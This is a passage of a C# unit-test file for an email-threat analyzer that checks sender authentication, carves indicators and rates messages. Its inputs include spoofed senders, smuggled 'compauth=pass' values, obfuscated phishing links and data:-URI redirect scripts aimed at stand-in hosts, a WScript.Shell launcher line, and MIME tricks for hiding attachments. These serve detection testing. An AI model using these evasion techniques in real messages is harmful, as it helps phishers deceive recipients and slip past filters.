        var email = $"From: \"ana@garden-club.org\" <docs@forms.example.org>\r\nReply-To: {replyTo}\r\nAuthentication-Results: mx.contoso.com; dmarc=pass header.from=forms.example.org\r\nTo: tom@contoso.com\r\nSubject: Plan\r\n\r\nHello";

        var result = new StaticArtifactAnalyzer(new IocExtractor(), ownDomains: ["contoso.com"]).Analyze("a.eml", Encoding.UTF8.GetBytes(email));

        Assert.Equal(isExcused, result.MatchedRules.All(r => r.RuleId != "NL-MAIL-002"));
    }

    /// <summary>Mail programs differ in which subject they show, so a harmless one must not hide another.</summary>
    [Theory]
    [InlineData("Subject: Plan\r\nSubject: Your PayPal account is suspended, see https://pay.example.net/a\r\n", "Plan / Your PayPal account is suspended, see https://pay.example.net/a", false)]
    [InlineData("Subject:\r\nSubject: See https://pay.example.net/a\r\n", "See https://pay.example.net/a", true)]
    [InlineData("Subject: See https://pay.example.net/a\r\nSubject: See https://pay.example.net/a\r\n", "See https://pay.example.net/a", true)]
    public void EverySubject_IsRead(string subjects, string expected, bool isBenign)
    {
        var email = $"Authentication-Results: mx.contoso.com; dmarc=pass header.from=garden.example.org\r\nFrom: a@garden.example.org\r\nTo: tom@contoso.com\r\nTo: eve@contoso.com\r\n{subjects}\r\nHello";

        var result = new StaticArtifactAnalyzer(new IocExtractor(), ownDomains: ["contoso.com"]).Analyze("a.eml", Encoding.UTF8.GetBytes(email));

        Assert.Equal((expected, "tom@contoso.com, eve@contoso.com"), (result.Email?.Subject, result.Email?.Recipients));
        Assert.Contains(result.CarvedIocs, i => i.Value == "https://pay.example.net/a");
        Assert.DoesNotContain(result.CarvedIocs, i => i.Value == "eve@contoso.com");
        Assert.Equal(isBenign, result.Verdict == ThreatVerdict.Benign);
    }

    [Fact]
    public void LongSender_CanHideAnother()
    {
        var hidden = $"Authentication-Results: mx.contoso.com; dmarc=pass header.from=garden.example.org\r\nFrom: a@garden.example.org,\r\n{string.Concat(Enumerable.Repeat($" ({new string('x', 900)})\r\n", 12))} Ana <ana@contoso.com>\r\nTo: tom@contoso.com\r\nSubject: Plan\r\n\r\nHello";

        Assert.Equal(ThreatVerdict.Unknown, Read(hidden).Verdict);
    }

    /// <summary>Exchange takes its marks out of what comes from outside, but perhaps not in every notation that others can read.</summary>
    [Theory]
    [InlineData("X-MS-Exchange-Organization-AuthAs: Internal", ThreatVerdict.Benign)]
    [InlineData("X-MS-Exchange-Organization-AuthAs : Internal", ThreatVerdict.Suspicious)]
    public void MarkOfExchange_CountsAsExchangeWritesIt(string mark, ThreatVerdict verdict)
    {
        var email = $"Received: from a by b.eurprd04.prod.outlook.com with HTTPS\r\nAuthentication-Results: dkim=none; dmarc=none\r\n{mark}\r\nFrom: SharePoint Team <it@contoso.com>\r\nTo: tom@contoso.com\r\nSubject: Plan\r\n\r\nHello";

        Assert.Equal(verdict, new StaticArtifactAnalyzer(new IocExtractor(), ownDomains: ["contoso.com"]).Analyze("a.eml", Encoding.UTF8.GetBytes(email)).Verdict);
    }

    [Fact]
    public void Draft_NeedsNoSender() =>
        Assert.Equal(ThreatVerdict.Benign, Read("To: tom@contoso.com\r\nSubject: Plan\r\nMIME-Version: 1.0\r\n\r\nHello").Verdict);

    /// <summary>
    /// A domain without DMARC lets everybody write its addresses into "From". When the server has seen where the email came from
    /// and has not confirmed that domain, a colleague's address says nothing.
    /// </summary>
    [Theory]
    [InlineData("spf=pass smtp.mailfrom=garden.example.org; dkim=pass header.d=garden.example.org; dmarc=none", ThreatVerdict.Unknown)]
    [InlineData("spf=pass smtp.mailfrom=garden.example.org; dkim=none; dmarc=none header.from=contoso.com", ThreatVerdict.Unknown)]
    [InlineData("spf=none smtp.mailfrom=contoso.com; dkim=none; dmarc=none", ThreatVerdict.Unknown)]
    [InlineData("dkim=pass header.d=garden.example.org; dmarc=none", ThreatVerdict.Unknown)]
    [InlineData("spf=temperror smtp.mailfrom=contoso.com; dkim=none; dmarc=temperror", ThreatVerdict.Unknown)]
    [InlineData("spf=fail smtp.mailfrom=contoso.com; dkim=fail; dmarc=fail header.from=contoso.com", ThreatVerdict.Suspicious)]
    [InlineData("spf=pass smtp.mailfrom=contoso.com; dkim=none; dmarc=none", ThreatVerdict.Benign)]
    [InlineData("spf=pass smtp.mailfrom=garden.example.org; dkim=pass header.d=mail.contoso.com; dmarc=none", ThreatVerdict.Benign)]
    [InlineData("spf=pass smtp.mailfrom=garden.example.org; dkim=none; dmarc=pass header.from=contoso.com", ThreatVerdict.Benign)]
    // Nothing was checked, as for an email that has never left the organisation
    [InlineData("dkim=none (message not signed); dmarc=none action=none", ThreatVerdict.Benign)]
    [InlineData("", ThreatVerdict.Benign)]
    public void ColleagueWhomTheServerHasNotConfirmed_IsNotHarmless(string checks, ThreatVerdict verdict)
    {
        var header = checks.Length > 0 ? $"Authentication-Results: mx.contoso.com; {checks}\r\n" : string.Empty;
        var email = $"{header}From: Ana Bauer <ana@contoso.com>\r\nTo: tom@contoso.com\r\nSubject: Plan\r\n\r\nHello Tom, please have a look at the plan for Tuesday.\r\n";

        Assert.Equal(verdict, new StaticArtifactAnalyzer(new IocExtractor(), ownDomains: ["contoso.com"]).Analyze("a.eml", Encoding.UTF8.GetBytes(email)).Verdict);
        Assert.Equal(verdict, Read(email).Verdict);
    }

    /// <summary>
    /// Behind a gateway that changes emails, the checks of every sender fail. Exchange says when it trusts the gateway, and
    /// calling all of them forged would bury the real ones.
    /// </summary>
    [Theory]
    [InlineData("compauth=pass reason=130", ThreatVerdict.Unknown, false)]
    [InlineData("compauth=pass (reason=130)", ThreatVerdict.Unknown, false)]
    [InlineData("compauth=pass reason=130;", ThreatVerdict.Unknown, false)]
    [InlineData("compauth=pass reason=100", ThreatVerdict.Suspicious, true)]
    [InlineData("compauth=pass reason=1301", ThreatVerdict.Suspicious, true)]
    [InlineData("compauth=fail reason=130", ThreatVerdict.Suspicious, true)]
    [InlineData("compauth=fail reason=001; compauth=pass reason=130", ThreatVerdict.Suspicious, true)]
    // The sender chooses these, or can have added the second header
    [InlineData("compauth=fail reason=000 smtp.mailfrom=\"a;compauth=pass reason=130\"@garden.example.org", ThreatVerdict.Suspicious, true)]
    [InlineData("compauth=none reason=451 (a; compauth=pass reason=130)", ThreatVerdict.Suspicious, true)]
    [InlineData("compauth=fail reason=000\r\nAuthentication-Results: spf=fail; compauth=pass reason=130", ThreatVerdict.Suspicious, true)]
    public void SenderForWhomATrustedGatewayVouches_IsNotCalledForged(string composite, ThreatVerdict verdict, bool isForged)
    {
        var email = $"Authentication-Results: spf=fail (sender IP is 192.0.2.7) smtp.mailfrom=garden.example.org; dkim=fail (body hash did not verify) header.d=garden.example.org;dmarc=fail action=none header.from=garden.example.org;{composite}\r\nFrom: Ana <ana@garden.example.org>\r\nTo: tom@contoso.com\r\nSubject: Plan\r\n\r\nHello Tom, please have a look at the plan for Tuesday.\r\n";

        var result = new StaticArtifactAnalyzer(new IocExtractor(), ownDomains: ["contoso.com"]).Analyze("a.eml", Encoding.UTF8.GetBytes(email));

        Assert.Equal((verdict, isForged), (result.Verdict, result.MatchedRules.Any(r => r.RuleId == "NL-MAIL-001")));
        Assert.Contains("dmarc=fail", result.Email!.Authentication, StringComparison.Ordinal);
    }

    /// <summary>Without a failed check there was nothing to accept, and the reason alone is no gap.</summary>
    [Theory]
    [InlineData("spf=pass smtp.mailfrom=garden.example.org; dkim=none;dmarc=none action=none header.from=garden.example.org;compauth=pass reason=130")]
    [InlineData("spf=softfail smtp.mailfrom=garden.example.org; dkim=none;dmarc=none action=none header.from=garden.example.org;compauth=pass reason=130")]
    public void SenderWhoseChecksDidNotFail_NeedsNobodyToVouch(string checks)
    {
        var email = $"Authentication-Results: {checks}\r\nFrom: Ana <ana@garden.example.org>\r\nTo: tom@contoso.com\r\nSubject: Plan\r\n\r\nHello Tom, please have a look at the plan for Tuesday.\r\n";

        var result = new StaticArtifactAnalyzer(new IocExtractor(), ownDomains: ["contoso.com"]).Analyze("a.eml", Encoding.UTF8.GetBytes(email));

        Assert.Equal(ThreatVerdict.Benign, result.Verdict);
        Assert.DoesNotContain(result.Findings, AnalysisGap.IsIn);
    }

    /// <summary>The domain that a server has checked can be written with other letters than the one that people see.</summary>
    [Fact]
    public void SenderWithAnUmlaut_IsTheOneThatWasChecked()
    {
        const string email = "Authentication-Results: mx.contoso.com; dmarc=pass header.from=xn--grten-gra.example.org\r\nFrom: a@g\u00E4rten.example.org\r\nTo: tom@contoso.com\r\nSubject: Plan\r\n\r\nHello";

        Assert.Equal(ThreatVerdict.Benign, new StaticArtifactAnalyzer(new IocExtractor(), ownDomains: ["contoso.com"]).Analyze("a.eml", Encoding.UTF8.GetBytes(email)).Verdict);
    }

    /// <summary>The sending server chooses the name with which it greets, and other servers than Exchange leave the header as the sender wrote it.</summary>
    [Theory]
    [InlineData("a", false)]
    [InlineData("a by c.prod.outlook.com with mapi", false)]
    [InlineData("a (b) by c.prod.outlook.com with mapi", false)]
    [InlineData("a\\) by c.prod.outlook.com with mapi", false)]
    [InlineData("a (by c.prod.outlook.com with mapi", false)]
    public void NameInAGreeting_DoesNotMakeAnEmailInternal(string greeting, bool isInternal)
    {
        var analyzer = new StaticArtifactAnalyzer(new IocExtractor(), ownDomains: ["contoso.com"]);
        var email = $"Received: from [192.0.2.1] (helo={greeting})\r\n by mx.contoso.com (Postfix); Mon, 21 Dec 2026 15:20:15 +0000\r\nFrom: ana@contoso.com\r\nX-MS-Exchange-Organization-AuthAs: Internal\r\nTo: tom@contoso.com\r\nSubject: Plan\r\n\r\nHello";

        Assert.Equal(isInternal, analyzer.Analyze("a.eml", Encoding.UTF8.GetBytes(email)).Findings.Any(f => f.Contains("sent inside the organisation", StringComparison.Ordinal)));
    }

    /// <summary>What an analyst searches for has to be there as it was, and the recipient is no indicator.</summary>
    [Fact]
    public void Indicators_AreWholeAndNotOfTheRecipient()
    {
        var email = "From: News <news@garden-club.org>\r\nReturn-Path: <1x-tom=contoso.com@bounce.garden-club.org>\r\nTo: tom@contoso.com\r\nMIME-Version: 1.0\r\nSubject: Plan\r\nContent-Type: multipart/mixed; boundary=b\r\n\r\n" +
            "--b\r\nContent-Type: text/plain\r\n\r\nThis went to tom@contoso.com and to al**n@contoso.com. <garden/pull/4240595624@forge.example.org> Skype/help@flowers.example.org or *desk@flowers.example.org*\r\n" +
            "--b\r\nContent-Type: text/calendar\r\n\r\nBEGIN:VCALENDAR\r\nDESCRIPTION:https://meet.garden-club.org/l/19meeting_RD8cx8hvkoNk\r\n BJrJlH0MBm/0\r\nEND:VCALENDAR\r\n--b--\r\n";

        var found = Read(email).CarvedIocs.Select(i => i.Value).ToList();

        Assert.Contains("1x-tom=contoso.com@bounce.garden-club.org", found);
        Assert.Contains("help@flowers.example.org", found);
        Assert.Contains("desk@flowers.example.org", found);
        Assert.Contains(Read(Message("Open https://www.flowers.example.net@garden.example.org* now", "text/plain")).CarvedIocs, i => i.Value == "garden.example.org");
        Assert.Contains("https://meet.garden-club.org/l/19meeting_RD8cx8hvkoNkBJrJlH0MBm/0", found);
        Assert.DoesNotContain(found, value => value.EndsWith("@contoso.com", StringComparison.Ordinal) || value == "contoso.com" || value.Contains("4240595624@", StringComparison.Ordinal));
    }

    /// <summary>These find the same message in other mailboxes. An identifier that no server would write is none.</summary>
    [Theory]
    [InlineData("<a.b=c@mail.example.org>", "<a.b=c@mail.example.org>")]
    [InlineData("  <a@mail.example.org> (added by relay)", "<a@mail.example.org>")]
    [InlineData("a@mail.example.org", null)]
    [InlineData("<a b@mail.example.org>", null)]
    public void MessageIdAndSender_AreKept(string header, string? expected)
    {
        var email = Read($"Message-ID: {header}\r\n{Message("Plan", "text/plain")}").Email!;

        Assert.Equal((expected, "ana@contoso.example", (ForwardedEmail?)null), (email.MessageId, email.SenderAddress, email.Forwarded));
        Assert.Null(Read($"Message-ID: <{new string('a', 1000)}>\r\n{Message("Plan", "text/plain")}").Email!.MessageId);
    }

    /// <summary>What a style hides from the reader is no way to hide the forward from the check.</summary>
    [Fact]
    public void ForwardThatAStyleHides_IsFound() =>
        Assert.Contains(
            Read(Message("<div style='display:none'><b>From:</b> Payroll &lt;hr@garden-club.org&gt;<br><b>Subject:</b> Payroll</div>", "text/html").Replace("Subject: ", "Subject: FW: ", StringComparison.Ordinal)).Findings,
            f => f.Contains("The email is a forward.", StringComparison.Ordinal));

    /// <summary>The identifier of the original is lost, so this is all that can find it in other mailboxes.</summary>
    [Theory]
    [InlineData("FW: Payroll", "From: Payroll <hr@garden-club.org>", "hr@garden-club.org", "Payroll")]
    [InlineData("[EXTERNAL] Fwd: Payroll", "From: Payroll", null, "RE: Payroll")]
    public void Forward_NamesTheOriginal(string subject, string from, string? sender, string expected) =>
        Assert.Equal(new ForwardedEmail(sender, expected), Read(Message($"{from}\r\nSubject: {expected}\r\n\r\nPlease", "text/plain").Replace("Subject: Garden", $"Subject: {subject}", StringComparison.Ordinal)).Email!.Forwarded);

    /// <summary>Templates bring a long style, and a forward to a whole team has a long list between the sender and the subject.</summary>
    [Fact]
    public void ForwardBehindAStyleAndWithManyRecipients_IsFound()
    {
        var people = string.Join("; ", Enumerable.Range(0, 40).Select(i => $"Colleague {i} &lt;colleague.{i}@contoso.example&gt;"));
        var body = $"<style>{new string('a', 60_000)}</style><p>see below</p><div><b>From:</b> Payroll &lt;hr@garden-club.org&gt;<br><b>To:</b> {people}<br><b>Subject:</b> Payroll</div>";

        Assert.Contains(Read(Message(body, "text/html").Replace("Subject: ", "Subject: FW: ", StringComparison.Ordinal)).Findings, f => f.Contains("The email is a forward.", StringComparison.Ordinal));
    }

    /// <summary>Whoever reads the case has to see what the recipient saw, and not what was put there for filters.</summary>
    [Theory]
    [InlineData("<p>Please <a href='https://a.example.org'>pay the fee</a> today.</p>", "Please pay the fee today.")]
    [InlineData("<style>p { color: red }</style><script>var a = 1;</script><title>x</title><p>Pay</p>", "Pay")]
    [InlineData("<div style='display:none;font-size:0'>Garden <span style='font-size:9px'>news</span></div><p>Pay</p>", "Pay")]
    [InlineData("<div style='font-size:0px'> . <div style='font-size:13px'>Pay</div></div>", "Pay")]
    [InlineData("<p style='display: none'>Garden<p>Pay", "Pay")]
    [InlineData("<div style='display:none'><div>a</div>b</div>Pay", "Pay")]
    [InlineData("<!-- Garden --><!--[if mso]>Outlook<![endif]--><!--[if !mso]><!-->Pay<!--<![endif]-->", "Pay")]
    [InlineData("<table><tr><td>Sum</td><td>9 &euro;</td></tr><tr><td>Due</td><td>today</td></tr></table>", "Sum 9 €\nDue today")]
    [InlineData("Dear\r\n Ana,<br><br><br><br><br>pay", "Dear Ana,\n\npay")]
    [InlineData("<div style='-webkit-backface-visibility:hidden;fill-opacity:0;max-height:0'>Pay</div>", "Pay")]
    [InlineData("<div style='display:none;display:block'>Pay</div>", "Pay")]
    [InlineData("<div style='white-space:nowrap'>x</div><b>From:</b>\r\nPay", "x\nFrom: Pay")]
    [InlineData("<div style='white-space:pre-wrap'>a  b</div><b>c</b>\r\nd", "a  b\nc d")]
    public void TextOfAnHtmlEmail_IsWhatIsShown(string html, string expected) =>
        Assert.Equal(expected, Read(Message(html, "text/html")).Email!.Text);

    [Fact]
    public void TextOfTheEmail_IsKeptAsItsReaderSeesIt()
    {
        Assert.Equal("Dear Ana,\n\nthe plan\u0020is ready.", Read(Message("Dear Ana,\r\n\r\n\r\n\r\nthe plan\u0007 is ready.\r\n", "text/plain")).Email!.Text);
        Assert.InRange(Read(Message(new string('a', 50_000), "text/plain")).Email!.Text!.Length, 1000, 4100);
        Assert.Null(Read(Message(string.Empty, "text/plain")).Email!.Text);
    }

    /// <summary>An analyst who reads of a macro tells the user to look for a document.</summary>
    [Fact]
    public void Script_IsNotCalledADocument()
    {
        var script = new StaticArtifactAnalyzer(new IocExtractor()).Analyze("plan.js", "var a = new ActiveXObject('WScript.Shell'); a.Run('calc.exe');"u8);

        var rule = Assert.Single(script.MatchedRules, r => r.RuleId == "NL-YARA-003");
        Assert.Equal("The script can start other programs.", rule.Description);
        Assert.Contains(AttackTechniqueMapper.Map([], [script]), t => t.Id == "T1059.007");
        Assert.DoesNotContain(AttackTechniqueMapper.Map([], [script]), t => t.Id == "T1059.005");
    }

    /// <summary>Attackers write headers that every program reads in another way. What one of them shows has to be found.</summary>
    [Theory]
    [InlineData("Content-Transfer-Encoding: base64 (a comment)")]
    [InlineData("Content-Transfer-Encoding: (a comment) base64")]
    [InlineData("Content-Transfer-Encoding: \"BASE64\";")]
    [InlineData("Content-Transfer-Encoding : base64")]
    [InlineData("Content-Transfer-Encoding: 7bit\r\nContent-Transfer-Encoding: base64")]
    [InlineData("Content-Transfer-Encoding: base64\r\nContent-Transfer-Encoding: 7bit")]
    public void AttachmentWithAnOddEncoding_IsRead(string header) =>
        AssertPageIsFound(Message($"--b\r\n{PageHeaders}{header}\r\n\r\n{EncodedPage}\r\n--b--\r\n"));

    [Theory]
    [InlineData("multipart/mixed; boundary=\"b\"; boundary=\"c\"")]
    [InlineData("multipart/mixed; boundary=\"c\"; boundary=\"b\"")]
    [InlineData("multipart/mixed (a comment); boundary=b")]
    [InlineData("multipart/mixed; boundary*=us-ascii''%62")]
    [InlineData("multipart/mixed; boundary=other")]
    [InlineData("multipart/mixed")]
    [InlineData("text/plain\r\nContent-Type: multipart/mixed; boundary=b")]
    [InlineData("multipart/mixed; boundary=b\r\nContent-Type: text/plain")]
    public void PartsWithAnOddBoundary_AreRead(string type) =>
        AssertPageIsFound(Message($"--b\r\n{PageHeaders}Content-Transfer-Encoding: base64\r\n\r\n{EncodedPage}\r\n--b--\r\n", type));

    [Fact]
    public void AttachmentsInOddPlaces_AreRead()
    {
        var part = $"--b\r\n{PageHeaders}Content-Transfer-Encoding: base64\r\n\r\n{EncodedPage}\r\n";
        Assert.All(
        [
            // Behind the end, with lines that end like those of old computers, behind a blank line, and with more headers than anyone needs
            Message($"--b\r\n\r\nHello\r\n--b--\r\n{part}--b--\r\n"),
            Message($"{part}--b--\r\n").Replace("\r\n", "\r", StringComparison.Ordinal),
            $"\r\n\r\n{Message($"{part}--b--\r\n")}",
            Message($"--b\r\n{string.Concat(Enumerable.Range(0, 2000).Select(i => $"X-{i}: a\r\n"))}{part["--b\r\n".Length..]}--b--\r\n"),

            // All parts encoded together, an old encoding, and blanks that a server has added to the end of lines
            Message(Convert.ToBase64String(System.Text.Encoding.ASCII.GetBytes($"{part}--b--\r\n")), "multipart/mixed; boundary=b\r\nContent-Transfer-Encoding: base64"),
            Message($"--b\r\n{PageHeaders}Content-Transfer-Encoding: x-uuencode\r\n\r\n{Uuencode(AttachedPage)}\r\n--b--\r\n"),
            Message($"--b\r\n{PageHeaders}Content-Transfer-Encoding: quoted-printable\r\n\r\n{AttachedPage.Replace("=", "=3D", StringComparison.Ordinal).Replace("action", "act=  \r\nion", StringComparison.Ordinal)}\r\n--b--\r\n")
        ], AssertPageIsFound);
    }

    private static string Uuencode(string text) => $"begin 644 a.html\r\n{string.Concat(System.Text.Encoding.ASCII.GetBytes(text).Chunk(45).Select(line =>
        $"{(char)(' ' + line.Length)}{string.Concat(line.Chunk(3).Select(group => string.Concat(new[] { 18, 12, 6, 0 }.Select(shift => (char)(' ' + (((group[0] << 16 | (group.Length > 1 ? group[1] << 8 : 0) | (group.Length > 2 ? group[2] : 0)) >> shift) & 63))))))}\r\n"))}`\r\nend";

    private static void AssertPageIsFound(string email)
    {
        var result = Read(email);

        Assert.Contains(result.CarvedIocs, i => i.Value == "https://collect.sign-in.example.net/p");
        Assert.True(result.Verdict == ThreatVerdict.Suspicious, $"{result.Verdict}: {string.Join(" | ", result.Findings)}");
        Assert.Contains(result.Attachments!, a => a.FileName == "a.html" && a.DetectedFileType == "HTML / Script Document");
    }

    /// <summary>With two boundaries on every level, the same attachment would be read hundreds of times.</summary>
    [Fact]
    public void ManyBoundaries_DoNotMultiplyTheEmail()
    {
        var content = Convert.ToBase64String(new byte[2_000_000]);
        var many = string.Concat(Enumerable.Range(0, 150).Select(i => $"; boundary=b{i}"));
        var starts = string.Concat(Enumerable.Range(0, 150).Select(i => $"--b{i}\r\nContent-Type: application/octet-stream; name=a\r\nContent-Transfer-Encoding: base64\r\n\r\n"));
        var nested = content;
        for (var level = 0; level < 6; level++)
        {
            nested = $"--c{level}\r\n--d{level}\r\nContent-Type: multipart/mixed; boundary=c{level - 1}; boundary=d{level - 1}\r\n\r\n{nested}";
        }

        Assert.All([Message($"{starts}{content}", $"multipart/mixed{many}"), Message(nested, "multipart/mixed; boundary=c5; boundary=d5")], email =>
        {
            var before = GC.GetAllocatedBytesForCurrentThread();
            var result = Read(email);

            Assert.Contains(result.Findings, f => f.Contains("more parts than are analysed") && AnalysisGap.IsIn(f));
            Assert.InRange(GC.GetAllocatedBytesForCurrentThread() - before, 0, 200_000_000);
        });
    }

    /// <summary>Whoever reads that there are too many attachments looks for them. It is no less careful, because an email can be made to take long.</summary>
    [Theory]
    [InlineData(1, "ran out of time")]
    [InlineData(51, "more parts than are analysed")]
    public void AnalysisThatRanOutOfTime_SaysSo(int attachments, string reason)
    {
        var parts = string.Concat(Enumerable.Range(0, attachments).Select(i => $"--b\r\nContent-Type: text/plain; name=a{i}.txt\r\nContent-Disposition: attachment\r\n\r\nHello\r\n"));
        var email = Encoding.ASCII.GetBytes($"From: a@garden.example.org\r\nTo: tom@contoso.com\r\nSubject: Plan\r\nMIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=b\r\n\r\n{parts}--b--\r\n");

        var result = new StaticArtifactAnalyzer(new IocExtractor()).Analyze("a.eml", email, depth: 0, new AnalysisBudget { MaxDuration = TimeSpan.Zero });

        Assert.Equal(reason, Assert.Single(new[] { "ran out of time", "more parts than are analysed" }, text => result.Findings.Any(f => f.Contains(text, StringComparison.Ordinal) && AnalysisGap.IsIn(f))));
        Assert.Equal(ThreatVerdict.Suspicious, result.Verdict);
    }

    /// <summary>A digest does not have to say that its parts are emails, and a page has other types for Gmail and for a watch.</summary>
    [Theory]
    [InlineData("multipart/digest", "\r\n{0}", true)]
    [InlineData("multipart/digest", "{0}", true)]
    [InlineData("Multipart/Digest", "Content-Type: message/rfc822\r\n\r\n{0}", true)]
    [InlineData("multipart/alternative", "Content-Type: text/x-amp-html\r\n\r\n{1}", false)]
    [InlineData("multipart/alternative", "Content-Type: text/watch-html\r\n\r\n{1}", false)]
    [InlineData("multipart/mixed", "Content-Type: text/x-amp-html; name=a.html\r\n\r\n{1}", false)]
    public void PartThatAProgramShows_IsReadAsWhatItIs(string type, string part, bool isEmail)
    {
        const string page = "<p>Confirm at <a href=\"https://login.evil-shop.example/a\">https://www.paypal.com/</a></p>";
        var inner = string.Format(System.Globalization.CultureInfo.InvariantCulture, part, $"From: PayPal <service@paypal-help.example>\r\nTo: tom@contoso.com\r\nSubject: Limited\r\nMIME-Version: 1.0\r\nContent-Type: text/html\r\n\r\n{page}", page);

        var result = Read($"From: a@garden.example.org\r\nTo: tom@contoso.com\r\nSubject: Plan\r\nMIME-Version: 1.0\r\nContent-Type: {type}; boundary=b\r\n\r\n--b\r\nContent-Type: text/plain\r\n\r\nHello\r\n--b\r\n{inner}\r\n--b--\r\n");

        Assert.Equal(isEmail ? "Limited" : "Plan", (isEmail ? result.Attachments!.Single() : result).Email!.Subject);
        Assert.Contains((isEmail ? result.Attachments!.Single() : result).MatchedRules, r => r.RuleId == "NL-MAIL-003");
        Assert.True(result.Verdict >= ThreatVerdict.Suspicious);
    }

    /// <summary>Read as single bytes, such a text has a zero behind each letter, and nothing is found in it.</summary>
    [Theory]
    [InlineData("iso-10646-ucs-2", true)]
    [InlineData("csUTF16LE", false)]
    [InlineData("\"utf-8, utf-16\"", false)]
    [InlineData("us-ascii", true)]
    public void WideText_IsReadWhateverItsNameIs(string charset, bool isBigEndian)
    {
        const string page = "<p>Confirm at <a href=\"https://login.evil-shop.example/a\">https://www.paypal.com/</a></p>";
        var content = Convert.ToBase64String((isBigEndian ? Encoding.BigEndianUnicode : Encoding.Unicode).GetBytes(page));

        Assert.Contains(Read($"From: a@garden.example.org\r\nTo: tom@contoso.com\r\nSubject: Plan\r\nMIME-Version: 1.0\r\nContent-Type: text/html; charset={charset}\r\nContent-Transfer-Encoding: base64\r\n\r\n{content}").MatchedRules, r => r.RuleId == "NL-MAIL-003");
    }

    /// <summary>Nobody but its recipient can read it.</summary>
    [Theory]
    [InlineData("text/plain", "-----BEGIN PGP MESSAGE-----\r\n\r\nhQEMA\r\n-----END PGP MESSAGE-----", ThreatVerdict.Unknown)]
    [InlineData("application/octet-stream; name=encrypted.asc", "-----BEGIN PGP MESSAGE-----\r\n\r\nhQEMA\r\n-----END PGP MESSAGE-----", ThreatVerdict.Unknown)]
    [InlineData("text/plain", "-----BEGIN PGP SIGNED MESSAGE-----\r\nHash: SHA256\r\n\r\nHello Tom\r\n-----BEGIN PGP SIGNATURE-----\r\n\r\niQEz\r\n-----END PGP SIGNATURE-----", ThreatVerdict.Benign)]
    [InlineData("application/pgp-keys; name=key.asc", "-----BEGIN PGP PUBLIC KEY BLOCK-----\r\n\r\nmQEN\r\n-----END PGP PUBLIC KEY BLOCK-----", ThreatVerdict.Benign)]
    public void EncryptedText_IsNotBenign(string type, string text, ThreatVerdict verdict) => Assert.Equal(verdict,
        Read($"From: a@garden.example.org\r\nTo: tom@contoso.com\r\nSubject: Plan\r\nMIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=b\r\n\r\n--b\r\nContent-Type: {type}\r\n\r\n{text}\r\n--b--\r\n").Verdict);

    /// <summary>No program is wrong when the email contradicts itself, so nobody knows what the recipient has seen.</summary>
    [Fact]
    public void EmailThatContradictsItself_IsNotBenign()
    {
        Assert.Equal(ThreatVerdict.Benign, Read(Message("--b\r\nContent-Type: text/plain\r\n\r\nHello\r\n--b--\r\n")).Verdict);
        Assert.All(["Content-Type: text/plain\r\nContent-Type: text/html", "Content-Type: text/plain\r\nContent-Transfer-Encoding: 7bit\r\nContent-Transfer-Encoding: base64", "Content-Type: text/plain\r\nContent-Disposition: inline\r\nContent-Disposition: attachment"], headers =>
        {
            var result = Read(Message($"--b\r\n{headers}\r\n\r\nHello\r\n--b--\r\n"));
            Assert.Equal(ThreatVerdict.Unknown, result.Verdict);
            Assert.Contains(result.Findings, f => f.Contains("in two ways") && AnalysisGap.IsIn(f));
        });
        Assert.Contains(Read(Message($"--b\r\n{string.Concat(Enumerable.Repeat("X: a\r\n", 6000))}Content-Type: text/plain\r\n\r\nHello\r\n--b--\r\n")).Findings, AnalysisGap.IsIn);
        Assert.Contains(Read(Message("--b\r\nContent-Type: message/external-body; access-type=URL; URL=\"https://files.sign-in.example.net/a\"\r\n\r\nContent-Type: text/html\r\n\r\n--b--\r\n")).Findings, f => f.Contains("https://files.sign-in.example.net/a") && AnalysisGap.IsIn(f));
    }

    /// <summary>A browser opens all of these, and an address that is not recognised cannot be blocked.</summary>
    [Theory]
    [InlineData("<a href='https:collect.sign-in.example.net/p'>x</a>")]
    [InlineData("<a href='https:\\\\collect.sign-in.example.net\\p'>x</a>")]
    [InlineData("<a href='//collect.sign-in.example.net/p'>x</a>")]
    [InlineData("<a href='https://%63ollect.sign-in.example.net/p'>x</a>")]
    [InlineData("<a href='https://collect\u3002sign-in\uFF0Eexample\uFF0Enet/p'>x</a>")]
    [InlineData("<a href='https://\uFF43ol\u00ADle\u200Bct.sign-in.example.net/p'>x</a>")]
    [InlineData("<a href='https://\u24D2ollect.sign-in.example.net/p'>x</a>")]
    [InlineData("<a href='https://\U0001D41Eollect.sign-in.example.net/p'>x</a>", "https://eollect.sign-in.example.net/p")]
    [InlineData("<a href='https://contoso.example@collect.sign-in.example.net/p'>x</a>", "https://contoso.example@collect.sign-in.example.net/p")]
    [InlineData("<a href='p'>x</a><base href='https://collect.sign-in.example.net/'>")]
    [InlineData("<!-- <base href='https://contoso.example/'> --><base href='https://collect.sign-in.example.net/'><a href='p'>x</a>")]
    [InlineData("<svg><a xlink:href='https://collect.sign-in.example.net/p'><text>x</text></a></svg>")]
    [InlineData("<!--[if mso]><v:roundrect href='https://collect.sign-in.example.net/p'></v:roundrect><![endif]-->")]
    [InlineData("<a href='data:text/html;base64,PHNjcmlwdD5sb2NhdGlvbj0naHR0cHM6Ly9jb2xsZWN0LnNpZ24taW4uZXhhbXBsZS5uZXQvcCc8L3NjcmlwdD4='>x</a>")]
    public void LinkInAnEmail_IsReadLikeABrowserDoes(string html, string address = "https://collect.sign-in.example.net/p") =>
        Assert.Contains(address, Read(Message($"<html><body><p>Hello</p>{html}</body></html>", "text/html; charset=utf-8")).CarvedIocs.Select(i => i.Value));

    /// <summary>Without a blank line, the first line of a text can look like a header.</summary>
    [Fact]
    public void TextWithoutABlankLine_IsNoHeader() =>
        Assert.Contains(Read(Message("--b\r\nLink : https://collect.sign-in.example.net/p\r\n--b--\r\n")).CarvedIocs, i => i.Value == "https://collect.sign-in.example.net/p");

    [Fact]
    public void PageInALink_CountsAsHidden()
    {
        var link = $"data:text/html;base64,{Convert.ToBase64String("<script>location='https://collect.sign-in.example.net/p'</script>"u8)}";

        Assert.Equal(20, Read(Message($"<html><body><p>Hello</p><a href='{link}'>x</a></body></html>", "text/html")).RiskScore);
        Assert.Equal(0, Read(Message("<html><body><p>Hello</p><a href='data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJ'>x</a></body></html>", "text/html")).RiskScore);
    }

    [Fact]
    public void AddressInTheSubjectOrInTwoLines_IsFound()
    {
        Assert.Contains(Read(Message("Hello", "text/plain").Replace("Garden", "Garden https://collect.sign-in.example.net/p <bo@contoso.example>", StringComparison.Ordinal)).CarvedIocs, i => i.Value == "https://collect.sign-in.example.net/p");
